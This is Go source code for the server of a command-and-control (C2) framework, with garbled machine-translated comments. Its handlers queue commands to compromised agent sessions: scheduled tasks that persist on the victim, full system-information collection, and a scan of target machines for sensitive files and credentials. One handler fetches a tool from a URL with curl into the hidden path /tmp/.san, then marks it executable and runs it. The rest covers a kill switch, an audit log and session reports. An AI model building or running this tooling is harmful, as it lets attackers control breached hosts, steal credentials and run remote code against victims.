package server

// c2_upgrade.go — C2 firstbatchupgradelevel（reference github-C2 featureface，baseat goc2 exec passwayimplement）：
//   scheduledtask（schedule） / Kill Switch / systeminformationsnapshot / sensitivefile搜collect /
//   scanbelowsend（fscan/nmap parametertransform） / auditlog
// allgo exec passusepassway，resultfall c2_audit table。

import (
	"database/sql"
	"encoding/json"
	"fmt"
	"net/http"
	"strings"
	"time"
)

// ---- auditlog ----

// ensureC2AuditTable 幂etcbuildtable。
func (s *Server) ensureC2AuditTable() {
	_, _ = s.m.PG().Exec(`CREATE TABLE IF NOT EXISTS c2_audit (
		id BIGSERIAL PRIMARY KEY,
		session_id TEXT NOT NULL DEFAULT '',
		hostname TEXT NOT NULL DEFAULT '',
		action TEXT NOT NULL,
		detail TEXT NOT NULL DEFAULT '',
		created_at TIMESTAMPTZ NOT NULL DEFAULT now()
	)`)
}

// c2Audit writeaudit。
func (s *Server) c2Audit(sessionID, hostname, action, detail string) {
	_, _ = s.m.PG().Exec(`INSERT INTO c2_audit (session_id, hostname, action, detail) VALUES ($1,$2,$3,$4)`,
		sessionID, hostname, action, truncateStr(detail, 2000))
}

// GET /api/tools/c2/audit?limit=50 — auditlogcolumntable。
func (s *Server) c2AuditList(w http.ResponseWriter, r *http.Request) {
	s.ensureC2AuditTable()
	limit := parseIntDefault(r.URL.Query().Get("limit"), 50)
	if limit <= 0 || limit > 200 {
		limit = 50
	}
	rows, err := s.m.PG().Query(`SELECT id, session_id, COALESCE(hostname,''), action, COALESCE(detail,''), created_at
		FROM c2_audit ORDER BY id DESC LIMIT $1`, limit)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	defer rows.Close()
	type item struct {
		ID        int64  `json:"id"`
		SessionID string `json:"session_id"`
		Hostname  string `json:"hostname"`
		Action    string `json:"action"`
		Detail    string `json:"detail"`
		CreatedAt string `json:"created_at"`
	}
	out := []item{}
	for rows.Next() {
		var it item
		var ts sql.NullTime
		if rows.Scan(&it.ID, &it.SessionID, &it.Hostname, &it.Action, &it.Detail, &ts) == nil {
			if ts.Valid {
				it.CreatedAt = ts.Time.Format("2006-01-02 15:04:05")
			}
			out = append(out, it)
		}
	}
	writeJSON(w, 200, map[string]any{"data": out})
}

// ---- scheduledtask（Agent side cron / systemd timer）----

// POST /api/tools/c2/schedule — append/columnoutput/deletescheduledtask。
// action: add {interval_sec, cmd} / ls / rm {job_id} / clear
func (s *Server) c2Schedule(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID   string `json:"session_id"`
		Action      string `json:"action"`
		IntervalSec int    `json:"interval_sec"`
		Cmd         string `json:"cmd"`
		JobID       int    `json:"job_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	if b.SessionID == "" {
		writeErr(w, 400, "session_id required")
		return
	}
	if b.Action == "add" {
		if b.IntervalSec < 10 {
			writeErr(w, 400, "intervalmost少 10 second")
			return
		}
		if b.Cmd == "" {
			writeErr(w, 400, "commandrequired")
			return
		}
	}
	cmd := c2ScheduleCmd(s.c2IsWin(r.Context(), b.SessionID), b.Action, b.IntervalSec, b.Cmd, b.JobID)
	if cmd == "" {
		writeErr(w, 400, "action: add/ls/rm/clear")
		return
	}
	result, err := s.c2ExecAndWait(r, b.SessionID, cmd)
	if err != nil {
		writeErr(w, 502, "executionfailed: "+err.Error())
		return
	}
	s.c2Audit(b.SessionID, "", "schedule_"+b.Action, fmt.Sprintf("interval=%d cmd=%s", b.IntervalSec, b.Cmd))
	s.c2GraphAction(b.SessionID, "schedule", "scheduledtask "+b.Action+"："+truncateStr(b.Cmd, 60), result, err == nil)
	writeJSON(w, 200, map[string]any{"data": map[string]any{"output": result}})
}

// ---- Kill Switch ----

// POST /api/tools/c2/kill — 紧急stopmachine：towardsall/pointsetsessionbelowsend kill。
func (s *Server) c2KillSwitch(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID string `json:"session_id"` // empty=all
	}
	_ = json.NewDecoder(r.Body).Decode(&b)

	targets := []string{}
	if b.SessionID != "" {
		targets = append(targets, b.SessionID)
	} else {
		clients, err := c2Client().ListClients(r.Context(), nil)
		if err == nil {
			for _, c := range clients {
				if m, ok := c.(map[string]any); ok {
					if id, _ := m["id"].(string); id != "" {
						targets = append(targets, id)
					}
				}
			}
		}
	}
	results := []map[string]any{}
	for _, id := range targets {
		_, err := c2Client().EnqueueTask(r.Context(), id, "exit", map[string]any{})
		st := "sent"
		if err != nil {
			st = "fail: " + err.Error()
		}
		results = append(results, map[string]any{"session_id": id, "status": st})
		s.c2Audit(id, "", "kill_switch", "")
	}
	writeJSON(w, 200, map[string]any{"data": results})
}

// ---- systeminformationsnapshot ----

// POST /api/tools/c2/sysinfo — 采collectfullvolumesysteminformation。
func (s *Server) c2Sysinfo(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID string `json:"session_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id required")
		return
	}
	cmds := c2SysinfoCmds(s.c2IsWin(r.Context(), b.SessionID))
	var sb strings.Builder
	sb.WriteString("===== systeminformationsnapshot =====\n\n")
	for _, c := range cmds {
		out, err := s.c2ExecAndWait(r, b.SessionID, c)
		if err != nil {
			sb.WriteString(fmt.Sprintf("--- %s ---\n[error] %s\n\n", c, err.Error()))
			continue
		}
		sb.WriteString(fmt.Sprintf("--- %s ---\n%s\n\n", c, out))
	}
	s.c2Audit(b.SessionID, "", "sysinfo", "")
	s.c2GraphAction(b.SessionID, "collect", "systeminformation采collect", truncateStr(sb.String(), 1500), true)
	writeJSON(w, 200, map[string]any{"data": map[string]any{"report": sb.String()}})
}

// ---- sensitivefile搜collect ----

// POST /api/tools/c2/sensitive — scantargetmachineaboveofsensitivefileandcredential。
func (s *Server) c2Sensitive(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID string `json:"session_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id required")
		return
	}
	cmds := c2SensitiveCmds(s.c2IsWin(r.Context(), b.SessionID))
	var sb strings.Builder
	sb.WriteString("===== sensitivefilescan =====\n\n")
	for _, c := range cmds {
		out, err := s.c2ExecAndWait(r, b.SessionID, c)
		if err != nil {
			continue
		}
		if strings.TrimSpace(out) != "" {
			sb.WriteString(fmt.Sprintf("--- %s ---\n%s\n\n", c, out))
		}
	}
	s.c2Audit(b.SessionID, "", "sensitive_scan", "")
	s.c2GraphAction(b.SessionID, "collect", "sensitivefilescan", truncateStr(sb.String(), 1500), true)
	writeJSON(w, 200, map[string]any{"data": map[string]any{"report": sb.String()}})
}

// ---- scanbelowsend ----

// POST /api/tools/c2/scan — downloadscantooltotargetmachineandexecution。
func (s *Server) c2ScanDeploy(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID string `json:"session_id"`
		URL       string `json:"url"`    // tooldownload URL（fscan/nmap etc）
		Args      string `json:"args"`   // commandrowparameter
		Action    string `json:"action"` // deploy_run / run / stop
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id required")
		return
	}
	var cmd string
	switch b.Action {
	case "deploy_run":
		if b.URL == "" {
			writeErr(w, 400, "tool URL required")
			return
		}
		cmd = fmt.Sprintf(`curl -sL '%s' -o /tmp/.san && chmod +x /tmp/.san && /tmp/.san %s`,
			b.URL, b.Args)
	case "run":
		cmd = fmt.Sprintf(`/tmp/.san %s`, b.Args)
	case "stop":
		cmd = `pkill -f '/tmp/.san' 2>/dev/null; echo "scan stopped"`
	default:
		writeErr(w, 400, "action: deploy_run/run/stop")
		return
	}
	result, err := s.c2ExecAndWait(r, b.SessionID, cmd)
	if err != nil {
		writeErr(w, 502, "executionfailed: "+err.Error())
		return
	}
	s.c2Audit(b.SessionID, "", "scan_"+b.Action, b.Args)
	writeJSON(w, 200, map[string]any{"data": map[string]any{"output": result}})
}

// ---- reportgenerate ----

// GET /api/tools/c2/report?session_id= — summarythissessionofsysteminformation+sensitivefile+commandhistory。
func (s *Server) c2Report(w http.ResponseWriter, r *http.Request) {
	sid := r.URL.Query().Get("session_id")
	if sid == "" {
		writeErr(w, 400, "session_id required")
		return
	}
	// pullgetthissessionalltaskresult
	tasks, err := c2Client().ListTasks(r.Context(), sid, nil)
	if err != nil {
		writeErr(w, 502, "checkinquirefailed: "+err.Error())
		return
	}
	var sb strings.Builder
	sb.WriteString("# C2 sessionreport\n\n")
	sb.WriteString(fmt.Sprintf("> session: `%s`\n> generatewhentime: %s\n\n", sid, time.Now().Format("2006-01-02 15:04:05")))

	// systemcount
	total := len(tasks)
	execCount := 0
	for _, t := range tasks {
		if m, ok := t.(map[string]any); ok {
			if tp, _ := m["type"].(string); tp == "exec" {
				execCount++
			}
		}
	}
	sb.WriteString(fmt.Sprintf("## 概览\n\n- tasktotalcount: %d\n- commandexecution: %d\n\n", total, execCount))

	// commandhistory
	sb.WriteString("## commandhistory\n\n")
	for _, t := range tasks {
		m, ok := t.(map[string]any)
		if !ok {
			continue
		}
		tp, _ := m["type"].(string)
		if tp != "exec" {
			continue
		}
		args, _ := m["args"].(map[string]any)
		cmd, _ := args["cmd"].(string)
		output, _ := m["output"].(string)
		createdAt, _ := m["createdAt"].(string)
		sb.WriteString(fmt.Sprintf("### %s — `%s`\n\n```\n%s\n```\n\n", createdAt, cmd, truncateStr(output, 500)))
	}

	// audit
	rows, _ := s.m.PG().Query(`SELECT action, COALESCE(detail,''), created_at FROM c2_audit
		WHERE session_id=$1 ORDER BY id DESC LIMIT 20`, sid)
	if rows != nil {
		defer rows.Close()
		sb.WriteString("\n## auditrecord\n\n")
		for rows.Next() {
			var action, detail string
			var ts sql.NullTime
			if rows.Scan(&action, &detail, &ts) == nil {
				t := ""
				if ts.Valid {
					t = ts.Time.Format("01-02 15:04:05")
				}
				sb.WriteString(fmt.Sprintf("- `%s` %s %s\n", t, action, detail))
			}
		}
	}
	writeJSON(w, 200, map[string]any{"data": map[string]any{"report": sb.String()}})
}

// ---- 辅助 ----

// c2ExecAndWait in handler insyncexecutioncommandandetcwaitresult。
func (s *Server) c2ExecAndWait(r *http.Request, sessionID, cmd string) (string, error) {
	tid, err := c2Client().EnqueueTask(r.Context(), sessionID, "exec", map[string]any{"cmd": cmd})
	if err != nil {
		return "", err
	}
	if tid == "" {
		return "", fmt.Errorf("no taskId")
	}
	// roundinquire
	deadline := time.Now().Add(30 * time.Second)
	for time.Now().Before(deadline) {
		time.Sleep(600 * time.Millisecond)
		tasks, err := c2Client().ListTasks(r.Context(), sessionID, nil)
		if err != nil {
			continue
		}
		for _, t := range tasks {
			m, ok := t.(map[string]any)
			if !ok {
				continue
			}
			id, _ := m["id"].(string)
			if id != tid {
				continue
			}
			if out, _ := m["output"].(string); out != "" {
				return out, nil
			}
			if st, _ := m["status"].(string); st == "done" || st == "completed" {
				return "", nil
			}
		}
	}
	return "", fmt.Errorf("30s timeout")
}
